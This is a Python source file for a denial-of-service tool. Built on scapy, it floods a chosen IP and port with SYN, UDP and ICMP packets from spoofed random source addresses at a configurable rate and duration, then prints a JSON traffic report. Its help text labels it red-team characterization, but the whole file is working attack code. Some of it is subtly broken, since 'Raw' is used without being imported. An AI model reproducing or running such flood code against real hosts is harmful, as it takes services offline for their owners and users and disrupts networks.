import asyncio
import time
import random
import json
import argparse
import signal
import sys

from scapy.all import IP, TCP, UDP, ICMP, send, RandIP, RandShort

DEFAULT_PACKETS_PER_SECOND = 1000
DEFAULT_DURATION = 60
MAX_PAYLOAD_SIZE = 1460

class AttackVector:
    def __init__(self, target_ip: str, target_port: int, rate: int, duration: int):
        self.target_ip = target_ip
        self.target_port = target_port
        self.rate = rate
        self.duration = duration
        self.packets_sent = 0
        self.bytes_sent = 0
        self.running = False

    async def run(self):
        self.running = True
        start_time = time.time()
        end_time = start_time + self.duration
        packet_interval = 1.0 / self.rate

        while time.time() < end_time and self.running:
            pkt = self._craft_packet()
            send(pkt, verbose=False)
            self.packets_sent += 1
            self.bytes_sent += len(pkt)
            await asyncio.sleep(packet_interval * (1 + random.uniform(-0.1, 0.1)))

        self.running = False

    def _craft_packet(self):
        raise NotImplementedError("Subclasses must implement _craft_packet")

class SYNFlood(AttackVector):
    def _craft_packet(self):
        return IP(src=RandIP(), dst=self.target_ip) / \
               TCP(sport=RandShort(), dport=self.target_port, flags='S', 
                   seq=random.randint(0, 2**32-1), window=random.randint(1024, 65535))

class UDPFlood(AttackVector):
    def _craft_packet(self):
        payload = bytes([random.randint(0, 255) for _ in range(MAX_PAYLOAD_SIZE)])
        return IP(src=RandIP(), dst=self.target_ip, flags='MF') / \
               UDP(sport=RandShort(), dport=self.target_port) / \
               Raw(load=payload)

class ICMPFlood(AttackVector):
    def _craft_packet(self):
        payload = bytes([random.randint(0, 255) for _ in range(MAX_PAYLOAD_SIZE)])
        return IP(src=RandIP(), dst=self.target_ip) / \
               ICMP(type=8, code=0) / \
               Raw(load=payload)

class DDoS_Engine:
    def __init__(self, target_ip: str, target_port: int, rate: int, duration: int):
        self.target_ip = target_ip
        self.target_port = target_port
        self.rate = rate
        self.duration = duration
        self.vectors = []
        self.stats = {'total_packets': 0, 'total_bytes': 0, 'start_time': None, 'end_time': None}

    def add_vector(self, vector_type: str):
        if vector_type == 'syn':
            self.vectors.append(SYNFlood(self.target_ip, self.target_port, self.rate, self.duration))
        elif vector_type == 'udp':
            self.vectors.append(UDPFlood(self.target_ip, self.target_port, self.rate, self.duration))
        elif vector_type == 'icmp':
            self.vectors.append(ICMPFlood(self.target_ip, self.target_port, self.rate, self.duration))
        else:
            raise ValueError(f"Unknown vector type: {vector_type}")

    async def start(self):
        self.stats['start_time'] = time.time()
        tasks = [vector.run() for vector in self.vectors]
        await asyncio.gather(*tasks)
        self.stats['end_time'] = time.time()

        for vector in self.vectors:
            self.stats['total_packets'] += vector.packets_sent
            self.stats['total_bytes'] += vector.bytes_sent

    def get_report(self):
        return {
            'target_ip': self.target_ip,
            'target_port': self.target_port,
            'duration': self.duration,
            'rate_per_vector': self.rate,
            'vectors': [v.__class__.__name__ for v in self.vectors],
            'total_packets_sent': self.stats['total_packets'],
            'total_bytes_sent': self.stats['total_bytes'],
            'elapsed_seconds': self.stats['end_time'] - self.stats['start_time'],
            'packets_per_second': self.stats['total_packets'] / (self.stats['end_time'] - self.stats['start_time'])
        }

async def main():
    parser = argparse.ArgumentParser(description='DDoS Tool — Red-Team Characterization')
    parser.add_argument('--target-ip', required=True, help='Target IP address')
    parser.add_argument('--target-port', type=int, required=True, help='Target port')
    parser.add_argument('--rate', type=int, default=DEFAULT_PACKETS_PER_SECOND)
    parser.add_argument('--duration', type=int, default=DEFAULT_DURATION)
    parser.add_argument('--vectors', nargs='+', choices=['syn', 'udp', 'icmp'], 
                        default=['syn', 'udp', 'icmp'], help='Attack vectors to use')
    args = parser.parse_args()

    engine = DDoS_Engine(args.target_ip, args.target_port, args.rate, args.duration)
    for vec in args.vectors:
        engine.add_vector(vec)

    def shutdown(sig, frame):
        for v in engine.vectors:
            v.running = False
        sys.exit(0)
    signal.signal(signal.SIGINT, shutdown)

    await engine.start()
    print(json.dumps({'status': 'completed', 'report': engine.get_report()}))

if __name__ == '__main__':
    asyncio.run(main())
